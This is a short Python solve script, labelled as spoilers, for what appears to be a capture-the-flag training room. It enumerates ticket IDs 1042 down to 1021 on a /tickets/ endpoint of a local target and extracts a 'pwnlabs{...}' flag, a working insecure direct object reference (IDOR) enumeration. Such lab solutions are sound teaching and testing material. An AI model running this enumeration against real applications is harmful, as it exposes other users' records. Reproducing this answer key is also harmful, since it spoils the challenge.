"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

for number in range(1042, 1020, -1):
    page = requests.get(f"{sys.argv[1]}/tickets/{number}", timeout=10).text
    if found := re.findall(r"pwnlabs\{\w+\}", page):
        print(number, found[0])
        break
